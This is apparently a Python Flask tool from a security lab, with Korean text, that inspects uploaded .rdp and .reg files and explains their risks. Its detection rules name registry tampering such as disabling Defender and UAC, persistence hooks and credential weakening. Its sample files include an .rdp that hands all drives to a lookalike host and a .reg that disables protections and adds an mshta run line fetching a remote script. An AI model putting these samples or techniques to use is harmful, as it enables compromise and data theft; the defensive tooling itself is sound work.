"""받은 설정 파일 살펴보기: 원격 접속 파일(.rdp)과 레지스트리 파일(.reg)을 두 번 누르면 무엇이 일어나는지 보여 준다.

파일을 실행하거나 적힌 곳에 접속하지 않는다. 넣은 파일은 저장하지 않는다.
"""

import ipaddress
import re
from dataclasses import dataclass, field

from flask import render_template, request

from lab.command_tool import covered, look_command
from lab.mail_check import fake_brand
from lab.pcap_base import SEVERITY_ORDER, clean
from lab.sent import sent_text
from lab.ssh_tool import Finding
from lab.url_tool import near_brand, readable

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
MAX_TEXT, MAX_ROWS, MAX_LISTED = 5_000_000, 150, 12
HIVES = {"HKLM": "HKEY_LOCAL_MACHINE", "HKCU": "HKEY_CURRENT_USER", "HKCR": "HKEY_CLASSES_ROOT", "HKU": "HKEY_USERS"}

# ---------- .rdp ----------
RDP_ROW = re.compile(r"[ \t]*([A-Za-z][\w ]{1,60}):([isb]):(.{0,20000})")
RDP_SURE = re.compile(r"(?im)^\ufeff?[ \t]*(?:full address|alternate full address|drivestoredirect|remoteapplicationmode|screen mode id|gatewayhostname|redirectclipboard|session bpp|desktopwidth|authentication level):[is]:")
SHARES = [
    ("redirectsmartcards", "스마트카드와 휴대전화 인증"), ("redirectwebauthn", "보안 키와 패스키 확인 창"), ("audiocapturemode", "마이크"), ("redirectlocation", "내 위치"), ("redirectclipboard", "복사한 글과 파일"),
    ("redirectprinters", "프린터"), ("redirectcomports", "직렬 포트의 기기"), ("redirectposdevices", "카드 단말기 같은 기기"),
]
LISTED_SHARES = [("camerastoredirect", "카메라"), ("devicestoredirect", "휴대전화와 카메라 같은 기기"), ("usbdevicestoredirect", "USB 기기")]
WEAK = {"복사한 글과 파일", "프린터"}
UPDATE_NOTE = "2026년 4월 보안 업데이트를 한 윈도우는 `.rdp` 파일을 열 때마다 무엇을 넘기는지 물어보고, 칸은 모두 꺼진 채로 시작합니다. **칸을 켜지 않으면 넘어가지 않습니다.** 업데이트하지 않은 컴퓨터는 파일에 적힌 대로 넘깁니다."

# ---------- .reg ----------
REG_HEAD = re.compile(r"\ufeff?\s{0,200}(?:Windows Registry Editor Version 5\.00|REGEDIT4)\b")
REG_KEY = re.compile(r"[ \t]*\[(-?)([^\n]{1,1000})\][ \t]*(?:;.*)?")
REG_VALUE = re.compile(r"[ \t]*(@|\"(?:\\.|[^\"\\]){0,1000}\")[ \t]*=[ \t]*(.*)")
SECRET_NAME = re.compile(r"(?i)passw|\bpwd|secret|token|api_?key|credential|private")
STARTERS = re.compile(r"(?i)\\currentversion\\(?:policies\\explorer\\)?run(?:once|onceex|services)?(?:\\|$)")


@dataclass
class Change:
    key: str
    name: str = ""
    data: object = None  # 글, 수, 또는 None(지움)
    kind: str = ""  # sz, dword, hex, drop(값을 지움), wipe(가지를 통째로 지움)

    def where(self):
        return clean(self.key, 200) + (f"  {clean(self.name, 80)}" if self.name else "")

    def value(self):
        if self.kind in ("drop", "wipe"):
            return "지움"
        if SECRET_NAME.search(self.name):
            return "(가림)"
        if self.kind == "hex":
            return f"(이진 자료 {self.data}바이트)"
        return str(self.data) if self.kind == "dword" else clean(covered(str(self.data)), 200)

    def text(self):
        return f"{self.where()} = {self.value()}"


def last(pattern, name=".*", value=None):
    """가지의 이름과 값의 이름이 맞고, 값이 조건에 맞는가."""
    key, name = re.compile(pattern, re.I), re.compile(name, re.I)
    return lambda c: bool(key.search(c.key) and name.fullmatch(c.name) and c.kind not in ("drop", "wipe") and (value is None or value(c.data)))


def num(*wanted):
    return lambda v: v in wanted


# (맞는 줄, 심각도, 제목, 까닭, 할 일)
BACK = "이미 열었다면 레지스트리 편집기에서 그 값을 지우거나 되돌리고 다시 켭니다."
RULES = [
    ((last(r"\\Windows Defender(?:\\Real-Time Protection|\\Spynet|\\MpEngine)?$", r"Disable(?:AntiSpyware|AntiVirus|RealtimeMonitoring|BehaviorMonitoring|IOAVProtection|OnAccessProtection|ScanOnRealtimeEnable|BlockAtFirstSeen|RoutinelyTakingAction)", num(1)),
      last(r"\\Windows Defender\\Exclusions\\"), last(r"\\Services\\(?:WinDefend|WdFilter|WdNisSvc|wscsvc|mpssvc|SecurityHealthService|Sense)$", "Start", num(4)), last(r"\\WindowsFirewall\\|\\FirewallPolicy\\", "EnableFirewall", num(0))),
     HIGH, "백신이나 방화벽을 끄거나 예외를 둠", "뒤이어 들어올 악성 프로그램을 막지 못하게 하는 줄입니다. '설치 전에 먼저 실행하세요'라는 안내와 함께 오는 일이 많습니다.", BACK + " 그다음 백신으로 전체 검사를 합니다."),
    ((last(r"\\Policies\\System$", "EnableLUA", num(0)), last(r"\\Policies\\System$", "ConsentPromptBehaviorAdmin", num(0))),
     HIGH, "'이 앱이 변경하도록 허용하시겠어요?' 창을 없앰", "프로그램이 관리자 권한을 가질 때 묻는 마지막 창입니다. 없애면 어떤 프로그램이든 소리 없이 컴퓨터 전체를 바꿉니다.", BACK),
    ((last(r"\\SystemCertificates\\(?:ROOT|AuthRoot|TrustedPublisher)\\Certificates\\", "Blob"),),
     HIGH, "믿을 인증기관이나 제작자를 몰래 더함", "이 인증서의 주인은 **은행과 메일의 HTTPS를 경고 없이 엿볼 수 있거나**, 자기 프로그램을 믿을 만한 것으로 보이게 합니다.", "회사가 알려 준 인증서가 아니면 `certmgr.msc`에서 지웁니다."),
    ((last(r"\\Image File Execution Options\\[^\\]+$", "Debugger"), last(r"\\SilentProcessExit\\[^\\]+$", "MonitorProcess"), last(r"\\Winlogon$", "Shell", lambda v: str(v).strip().lower() != "explorer.exe"),
      last(r"\\Winlogon$", "Userinit", lambda v: not re.fullmatch(r"(?i)(?:c:\\windows\\system32\\)?userinit\.exe,?", str(v).strip())), last(r"\\CurrentVersion\\Windows$", "AppInit_DLLs", lambda v: bool(str(v).strip())),
      last(r"\\Command Processor$", "AutoRun", lambda v: bool(str(v).strip())), last(r"(?:^|\\)(?:exe|bat|cmd|com)file\\shell\\open\\command$", "", lambda v: str(v).strip() != '"%1" %*')),
     HIGH, "다른 프로그램을 켤 때 끼어들어 실행됨", "계산기나 명령 창을 켜도, 심지어 로그인만 해도 여기 적힌 프로그램이 먼저 실행됩니다. 작업 관리자의 '시작 앱'에는 나오지 않습니다.", BACK + " 적힌 파일은 백신으로 검사합니다."),
    ((last(r"\\SecurityProviders\\WDigest$", "UseLogonCredential", num(1)), last(r"\\Control\\Lsa$", "RunAsPPL", num(0)), last(r"\\Control\\Lsa$", "LmCompatibilityLevel", num(0, 1, 2)), last(r"\\Control\\Lsa$", "NoLMHash", num(0))),
     HIGH, "로그인 비밀번호를 훔치기 쉽게 되돌림", "윈도우가 비밀번호를 메모리에 그대로 두거나, 오래된 약한 방식으로 보내게 합니다. 평범한 사용자에게 필요한 일이 없습니다.", BACK + " 그 뒤로 로그인한 계정의 비밀번호를 바꿉니다."),
    ((last(r"\\Policies\\(?:Google\\Chrome|Microsoft\\Edge|BraveSoftware\\Brave|Naver\\Whale)\\ExtensionInstallForcelist$"), last(r"\\(?:Google\\Chrome|Microsoft\\Edge)\\(?:Native\w+|Extensions)\\")),
     HIGH, "브라우저에 확장 프로그램을 강제로 넣음", "사용자가 지울 수 없는 확장 프로그램이 됩니다. 모든 사이트의 글과 쿠키를 읽을 수 있습니다.", "회사의 관리자가 준 파일이 아니면 그 값을 지우고 `chrome://policy`가 비었는지 봅니다."),
    ((last(r"\\Terminal Services\\Client$", "RedirectionWarningDialogVersion", num(1)),),
     HIGH, "원격 접속 파일을 열 때 나오는 새 경고를 없앰", "2026년 4월부터 윈도우는 `.rdp` 파일이 디스크와 클립보드를 넘기려 하면 하나씩 물어봅니다. 이 값은 그 창을 **예전 모양으로 되돌립니다.** 회사 관리자가 잠깐 쓰라고 만든 값입니다.", BACK + " 이 파일과 함께 온 `.rdp` 파일은 열지 않습니다."),
    ((last(r"\\Terminal Server$", "fDenyTSConnections", num(0)), last(r"\\WinStations\\RDP-Tcp$", "UserAuthentication", num(0)), last(r"\\Policies\\System$", "LocalAccountTokenFilterPolicy", num(1)), last(r"\\Lanman(?:Server|Workstation)\\Parameters$", "(?:SMB1|AllowInsecureGuestAuth)", num(1))),
     MIDDLE, "바깥에서 들어오는 길을 넓힘", "원격 데스크톱이나 옛 파일 공유를 켭니다. 직접 원격으로 쓰려고 켜는 사람도 있습니다.", "쓰지 않는 기능이면 되돌립니다. 쓰더라도 공유기에서 3389와 445를 열지 않습니다."),
    ((last(r"\\Winlogon$", "DefaultPassword"), last(r"\\Winlogon$", "AutoAdminLogon", lambda v: str(v).strip() == "1")),
     MIDDLE, "비밀번호를 적어 두고 저절로 로그인함", "비밀번호가 **암호화되지 않은 글**로 레지스트리에 남습니다. 이 컴퓨터를 쓰는 누구나 읽을 수 있고, 파일에도 그대로 적혀 있습니다.", "값을 지우고 비밀번호를 바꿉니다. 꼭 필요하면 Sysinternals의 Autologon으로 정합니다."),
    ((last(r"\\Internet Settings$", "(?:ProxyServer|AutoConfigURL)", lambda v: bool(str(v).strip())), last(r"\\Tcpip\\Parameters(?:\\Interfaces\\[^\\]+)?$", "(?:Dhcp)?NameServer", lambda v: bool(str(v).strip()))),
     MIDDLE, "인터넷이 다른 서버를 거치게 함", "그 서버의 주인은 어디에 접속하는지 모두 알고, 다른 사이트로 보낼 수도 있습니다.", "내가 쓰는 회사나 VPN의 주소가 아니면 지웁니다."),
    ((last(r"\\Policies\\(?:System|Explorer)$", "(?:DisableTaskMgr|DisableRegistryTools|DisableCMD|NoRun|NoControlPanel|NoFolderOptions|NoClose)", num(1, 2)),),
     MIDDLE, "작업 관리자 같은 도구를 못 쓰게 함", "이상한 프로그램을 찾아 끄지 못하게 합니다. PC방이나 전시장의 컴퓨터에서는 일부러 씁니다.", BACK),
    ((last(r"\\Policies\\(?:System|Attachments)$", "(?:SaveZoneInformation|HideZoneInfoOnProperties)", num(1)), last(r".", "(?:EnableSmartScreen|SmartScreenEnabled)", lambda v: str(v).lower() in ("0", "off")), last(r"\\Office\\[\d.]+\\\w+\\Security$", "VBAWarnings", num(1)), last(r"\\Office\\[\d.]+\\\w+\\Security$", "(?:AccessVBOM|BlockContentExecutionFromInternet)", lambda v: v in (0, 1))),
     MIDDLE, "받은 파일을 열 때의 경고를 줄임", "인터넷에서 받은 파일이라는 표시나, 알려지지 않은 프로그램과 매크로를 막는 창을 줄입니다.", BACK),
    ((last(r"\\WindowsUpdate(?:\\AU)?$", "(?:NoAutoUpdate|DisableWindowsUpdateAccess|SetDisableUXWUAccess)", num(1)), last(r"\\Services\\wuauserv$", "Start", num(4))),
     MIDDLE, "윈도우 업데이트를 끔", "그 뒤에 알려진 구멍이 고쳐지지 않고 남습니다.", BACK + " 시간이 맞지 않는 것이 문제라면 '사용 시간'을 정합니다."),
    ((last(r"\\PowerShell\\(?:ScriptBlockLogging|ModuleLogging|Transcription)$", "Enable\\w+", num(0)), last(r"\\Services\\EventLog$", "Start", num(4)), last(r"\\Policies\\System\\Audit$", "ProcessCreationIncludeCmdLine_Enabled", num(0))),
     MIDDLE, "컴퓨터가 남기는 기록을 끔", "나중에 무슨 일이 있었는지 알아낼 수 없게 됩니다.", BACK),
]


@dataclass
class Looked:
    kind: str = ""
    facts: list = field(default_factory=list)  # (이름, 값)
    findings: list = field(default_factory=list)
    changes: list = field(default_factory=list)  # (가지, 이름, 값)
    notes: list = field(default_factory=list)

    def add(self, severity, title, proof, why, fix):
        proof = list(dict.fromkeys(proof))
        self.findings.append(Finding(severity, title, proof[:MAX_LISTED] + ([f"… 그 밖에 {len(proof) - MAX_LISTED}줄"] if len(proof) > MAX_LISTED else []), why, fix))


def host_of(address):
    """주소에서 포트를 뗀 이름."""
    m = re.fullmatch(r"\[([0-9a-fA-F:.]{2,45})\](?::\d{1,5})?|([^:\s]{1,253})(?::\d{1,5})?", address.strip())
    return (m[1] or m[2]).rstrip(".").lower() if m else address.strip().lower()[:253]


def inside(host):
    """회사 안의 컴퓨터이거나, 마이크로소프트의 클라우드 PC인가."""
    try:
        ip = ipaddress.ip_address(host)
    except ValueError:
        return "." not in host or host.endswith((".local", ".lan", ".internal", ".corp", ".wvd.microsoft.com"))
    return ip.is_private and not any(ip.version == 4 and ip in ipaddress.ip_network(n) for n in ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24"))


def look_rdp(text):
    got = {}
    for row in text.splitlines()[:5000]:
        if m := RDP_ROW.fullmatch(row):
            got[m[1].strip().lower()] = m[3].strip()
    out, on = Looked("rdp"), lambda key: got.get(key) == "1"
    main, other = got.get("full address", ""), got.get("alternate full address", "")
    host = host_of(other or main)
    home = bool(host) and all(inside(host_of(a)) for a in (main, other) if a)
    signed = bool(got.get("signature"))
    out.facts = [("접속하는 곳", clean(readable(host), 120) or "적혀 있지 않음")]
    if got.get("gatewayhostname"):
        out.facts.append(("거쳐 가는 곳", clean(host_of(got["gatewayhostname"]), 120)))
    app = clean(got.get("remoteapplicationname") or got.get("remoteapplicationprogram", "").strip("|"), 120) if on("remoteapplicationmode") else ""
    out.facts += [("화면", f"프로그램 하나만 보임: {app or '이름 없음'}" if on("remoteapplicationmode") else "상대 컴퓨터의 화면 전체"), ("서명", "있음" if signed else "없음")]
    stop = "**열지 않습니다.** 보냈다는 회사에 전화로 물어보고 지웁니다. 이미 열었다면 접속을 끊고 네트워크를 끈 뒤 담당자에게 알립니다."
    if main and other and host_of(main) != host_of(other):
        out.add(HIGH, "적힌 주소가 둘이고 서로 다름", [f"full address: {clean(main, 120)}", f"alternate full address: {clean(other, 120)}"], "하나는 보여 주려고, 하나는 접속하려고 적은 것일 수 있습니다. 정상 파일은 두 주소가 같거나 하나뿐입니다.", stop)
    if not home and (real := near_brand(host) or fake_brand(host)):
        out.add(HIGH, "아는 회사를 흉내 낸 주소", [f"{clean(readable(host), 120)} ({real} 아님)"], "이름만 비슷한 남의 서버입니다.", stop)
    drives = got.get("drivestoredirect", "")
    if drives or on("redirectdrives"):
        every = drives == "*" or on("redirectdrives") and not drives
        proof = [f"drivestoredirect: {clean(drives, 100)}"] if drives else ["redirectdrives: 1"]
        out.add(MIDDLE if home else HIGH, "내 컴퓨터의 디스크를 " + ("모두 " if every else "") + "상대에게 넘김", proof, "접속해 있는 동안 상대 컴퓨터에서 **내 파일을 읽고, 바꾸고, 새로 넣을 수 있습니다.** 내 컴퓨터에서 아무것도 실행되지 않으므로 백신은 조용합니다. 2024년에 서명까지 한 이런 파일이 여러 나라의 기관에 메일로 뿌려졌습니다.",
                "회사의 원격 근무 파일이라면 꼭 필요한지 관리자에게 물어봅니다. 필요한 드라이브 하나만 켭니다." if home else stop)
    if on("remoteapplicationmode"):
        proof = [f"remoteapplicationname: {app or '없음'}"] + ([f"remoteapplicationicon: {clean(got['remoteapplicationicon'], 150)}"] if got.get("remoteapplicationicon") else [])
        out.add(LOW if home else HIGH, "상대의 프로그램이 내 컴퓨터의 창처럼 보임", proof, "원격 화면이라는 표시 없이 창 하나만 뜹니다. 여기에 비밀번호를 치면 상대에게 갑니다." + (" 아이콘도 윈도우의 것을 빌려 씁니다." if len(proof) > 1 else ""), "회사가 나누어 준 파일이면 정상입니다." if home else stop)
    if names := re.findall(r"%\w{1,40}%", got.get("remoteapplicationcmdline", "")):
        out.add(MIDDLE if home else HIGH, "접속하면서 내 컴퓨터의 정보를 보냄", [f"remoteapplicationcmdline: {' '.join(names[:10])}"], "사용자 이름과 회사의 내부 이름 같은 값이 채워져 상대에게 갑니다. 다음 공격에서 진짜처럼 꾸미는 데 씁니다.", stop if not home else "왜 필요한지 관리자에게 물어봅니다.")
    shares = [f"{key}: {word}" for key, word in SHARES if on(key)] + [f"{key}: {word}" for key, word in LISTED_SHARES if got.get(key)]
    if shares:
        weak = all(s.partition(": ")[2] in WEAK for s in shares)
        out.add(LOW if home or weak else MIDDLE, "접속하는 동안 함께 넘기는 것", shares, "복사해 둔 비밀번호도 상대가 읽습니다. 보안 키와 스마트카드를 넘기면, 상대가 띄운 로그인에 **내 손으로 확인**을 눌러 주게 될 수 있습니다.", "경고 창에서 꼭 필요한 것만 켭니다. 접속하기 전에 복사해 둔 비밀번호를 다른 글로 덮습니다.")
    if got.get("authentication level") == "0":
        out.add(MIDDLE, "상대가 진짜인지 확인하지 않고 접속함", ["authentication level: 0"], "같은 와이파이의 누군가가 그 컴퓨터인 척해도 경고가 나오지 않습니다. 그 화면에 친 비밀번호가 새어 나갑니다.", "`authentication level:i:2`로 바꾸어 다르면 묻게 합니다.")
    if got.get("enablecredsspsupport") == "0":
        out.add(MIDDLE, "접속한 다음에 비밀번호를 치게 함", ["enablecredsspsupport: 0"], "로그인하기 전에 상대의 화면부터 열립니다. 가짜 컴퓨터가 로그인 화면을 그려 놓고 비밀번호를 받을 수 있습니다.", "회사의 옛 장비 때문이 아니면 이 줄을 지웁니다.")
    if got.get("password 51"):
        out.add(MIDDLE, "비밀번호가 함께 들어 있음", ["password 51: (가림)"], "만든 사람의 윈도우 계정으로 암호화되어 있어 다른 컴퓨터에서는 풀리지 않습니다. 하지만 **그 컴퓨터에 들어온 악성 프로그램은 바로 풉니다.**", "저장하지 않게 하고, 파일을 남에게 보내지 않습니다.")
    if signed and not home:
        out.notes.append("**서명이 있다고 안전한 것은 아닙니다.** 누구의 이름인지, 고친 데가 없는지만 알려 줍니다. 가짜 주소로도 인증서를 공짜로 받을 수 있습니다. 이 화면은 서명이 맞는지 확인하지 않습니다.")
    out.notes.append(UPDATE_NOTE)
    return out


def unhex(kind, body):
    """hex(1), hex(2), hex(7)은 UTF-16 글이다. 나머지는 크기만."""
    data = bytes(int(x, 16) for x in re.findall(r"\b[0-9a-fA-F]{2}\b", body[:200_000]))
    if kind in ("1", "2", "7"):
        return "sz", data.decode("utf-16-le", "replace").rstrip("\0").replace("\0", " | ")
    if kind == "4" and len(data) == 4:
        return "dword", int.from_bytes(data, "little")
    return "hex", len(data)


def read_reg(text):
    changes, key, dropped = [], "", False
    rows = iter(text.splitlines()[:200_000])
    for row in rows:
        if m := REG_KEY.fullmatch(row):
            hive, _, rest = m[2].partition("\\")
            key, dropped = HIVES.get(hive.upper(), hive.upper()) + ("\\" + rest if rest else ""), bool(m[1])
            if dropped:
                changes.append(Change(key, kind="wipe"))
            continue
        if not key or dropped or len(row) > 100_000 or not (m := REG_VALUE.fullmatch(row)):
            continue
        name = "" if m[1] == "@" else re.sub(r"\\(.)", r"\1", m[1][1:-1])
        body = m[2].strip()
        if body.startswith("hex"):
            parts = [body]
            while parts[-1].endswith("\\") and len(parts) < 20_000 and (more := next(rows, None)) is not None:
                parts.append(more.strip())
            h = re.match(r"hex(?:\((\w)\))?:", body)
            kind, data = unhex(h[1], "".join(parts)[h.end():]) if h else ("hex", 0)
        elif d := re.match(r"(?i)dword:([0-9a-f]{1,8})\b", body):
            kind, data = "dword", int(d[1], 16)
        elif s := re.match(r"\"((?:\\.|[^\"\\])*)\"", body):
            kind, data = "sz", re.sub(r"\\(.)", r"\1", s[1])
        elif body.startswith("-"):
            kind, data = "drop", None
        else:
            continue
        changes.append(Change(key, name, data, kind))
    return changes


def look_reg(text):
    out, changes = Looked("reg"), read_reg(text)
    for tests, severity, title, why, fix in RULES:
        if hit := [c.text() for c in changes if any(test(c) for test in tests)]:
            out.add(severity, title, hit, why, fix)
    look_runs(changes, out)
    boot = [c.where() + " = 지움" for c in changes if c.kind == "wipe" and re.search(r"(?i)\\Control\\SafeBoot(?:\\|$)", c.key)]
    if boot:
        out.add(HIGH, "안전 모드로 켤 수 없게 함", boot, "악성 프로그램을 지울 때 쓰는 마지막 길입니다. 지우면 되돌리기 어렵습니다.", "열지 않습니다. 이미 열었다면 시스템 복원 지점으로 되돌립니다.")
    dropped = sum(c.kind in ("drop", "wipe") for c in changes)
    out.facts = [("쓰는 값", f"{len(changes) - dropped}개"), ("지우는 것", f"{dropped}개"), ("미치는 곳", "컴퓨터 전체" if any(not c.key.startswith("HKEY_CURRENT_USER") for c in changes) else "내 계정만")]
    out.changes = [(clean(c.key, 220), clean(c.name, 80) or ("(가지 전체)" if c.kind == "wipe" else "(기본값)"), c.value()) for c in changes[:MAX_ROWS]]
    if len(changes) > MAX_ROWS:
        out.notes.append(f"표에는 {MAX_ROWS}줄만 보여 줍니다. 모두 {len(changes)}줄입니다.")
    out.notes.append("`.reg` 파일을 두 번 누르면 '계속하시겠습니까?'를 두 번 묻고 **모든 줄을 한꺼번에** 씁니다. 되돌리는 버튼은 없습니다.")
    return out


def look_runs(changes, out):
    """켤 때마다 실행되는 것과, 값에 숨은 위험한 명령."""
    starts, bad, services, other = [], [], [], []
    for c in changes:
        if c.kind != "sz" or not str(c.data).strip():
            continue
        body = str(c.data)
        risky = ""
        if len(body) < 20_000 and re.search(r"(?i)\.exe\b|powershell|mshta|cmd(?:\.exe)?\s+/|script|rundll32|regsvr32|https?:", body):
            risky = next((i.title for i in look_command(body).issues if i.severity == HIGH), "")
        if risky:
            bad.append(f"{c.text()} ({risky})")
        elif STARTERS.search(c.key):
            starts.append(c.text())
        elif re.search(r"(?i)\\Services\\[^\\]+$", c.key) and c.name.lower() == "imagepath" or c.name.lower() == "stubpath":
            services.append(c.text())
        elif re.search(r"(?i)^HKEY_CURRENT_USER\\Software\\Classes\\CLSID\\.*\\InprocServer32$", c.key) and not c.name:
            other.append(c.text())
    if bad:
        out.add(HIGH, "값 속에 위험한 명령이 있음", bad, "레지스트리에 적어 둔 명령은 파일이 없어 눈에 띄지 않습니다. 켜거나 어떤 프로그램을 열 때 실행됩니다.", "열지 않습니다. 명령이 하는 일은 `/tools/command`에 붙여 넣어 봅니다.")
    if starts:
        out.add(MIDDLE, "컴퓨터를 켤 때마다 실행되게 함", starts, "정상 프로그램도 이렇게 등록하지만, 보통은 설치 프로그램이 직접 합니다. `.reg` 파일로 따로 줄 까닭이 거의 없습니다.", "적힌 파일이 무엇인지 모르면 열지 않습니다. 이미 열었다면 작업 관리자의 '시작 앱'에서 끕니다.")
    if services:
        out.add(MIDDLE, "서비스나 로그인 때의 작업을 등록함", services, "로그인하기 전부터 높은 권한으로 돌 수 있습니다.", "아는 프로그램의 것이 아니면 열지 않습니다.")
    if other:
        out.add(MIDDLE, "내 계정에서만 윈도우의 부품을 바꿔 끼움", other, "관리자 권한 없이 탐색기 같은 프로그램에 끼어드는 방법입니다. 윈도우 11의 옛 우클릭 메뉴를 되살리는 줄은 값이 비어 있어 여기에 나오지 않습니다.", "적힌 DLL이 아는 프로그램의 것인지 봅니다.")


def look_setfile(text):
    if not text.strip():
        raise ValueError("받은 `.rdp`나 `.reg` 파일을 올리세요. **두 번 누르지 말고** 이 화면의 '파일' 칸에 넣습니다.")
    text = text[:MAX_TEXT]
    if REG_HEAD.match(text):
        out = look_reg(text)
        if not out.changes:
            raise ValueError("레지스트리 파일의 첫 줄은 있는데, 바꾸는 줄이 없습니다. 파일을 통째로 올려 주세요.")
    elif RDP_SURE.search(text):
        out = look_rdp(text)
    else:
        raise ValueError("`.rdp`나 `.reg` 파일이 아닌 것 같습니다. 바로가기(`.lnk`, `.url`)는 `/tools/lnk`에서, 스크립트는 `/tools/command`에서 봅니다.")
    out.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return out


def is_setfile(text):
    """원격 접속 파일이나 레지스트리 파일인가."""
    if not isinstance(text, str):
        return False
    return bool(REG_HEAD.match(text[:2000])) or len(RDP_SURE.findall(text[:50_000])) >= 2


SAMPLES = {
    "rdp": ("메일로 온 '보안 연결 점검'.rdp", """\
full address:s:kr-1-storage.cloud-check.example
alternate full address:s:kr-1-storage.cloud-check.example
drivestoredirect:s:*
redirectclipboard:i:1
redirectprinters:i:1
redirectsmartcards:i:1
redirectwebauthn:i:1
remoteapplicationmode:i:1
remoteapplicationname:s:보안 저장소 연결 점검
remoteapplicationprogram:s:||보안 저장소 연결 점검
remoteapplicationicon:s:C:\\Windows\\SystemApps\\Microsoft.Windows.SecHealthUI_cw5n1h2txyewy\\Assets\\Health.contrast-white.ico
remoteapplicationcmdline:s:%USERPROFILE% %COMPUTERNAME% %USERDNSDOMAIN%
signscope:s:Full Address,Alternate Full Address,DrivesToRedirect
signature:s:AQABAAEAAAA=
"""),
    "reg": ("설치 전에 실행하라는 '준비'.reg", r"""Windows Registry Editor Version 5.00

; 설치가 막히지 않게 해 줍니다
[HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender]
"DisableAntiSpyware"=dword:00000001

[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System]
"ConsentPromptBehaviorAdmin"=dword:00000000

[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]
"Updater"="mshta https://setup-help.example/u.hta"
"""),
    "good": ("재택근무용 회사 .rdp", "full address:s:pc-117.office.internal\nprompt for credentials:i:1\nauthentication level:i:2\ndrivestoredirect:s:\nredirectclipboard:i:1\nscreen mode id:i:2\n"),
}


def register(app):
    @app.route("/tools/setfile", methods=["GET", "POST"])
    def setfile_tool():
        looked, error = None, None
        if request.method == "POST":
            sample = SAMPLES.get(request.form.get("sample", ""))
            try:
                looked = look_setfile(sample[1] if sample else sent_text())
            except ValueError as exc:
                error = str(exc)
        return render_template("setfile_tool.html", looked=looked, error=error, samples=SAMPLES)
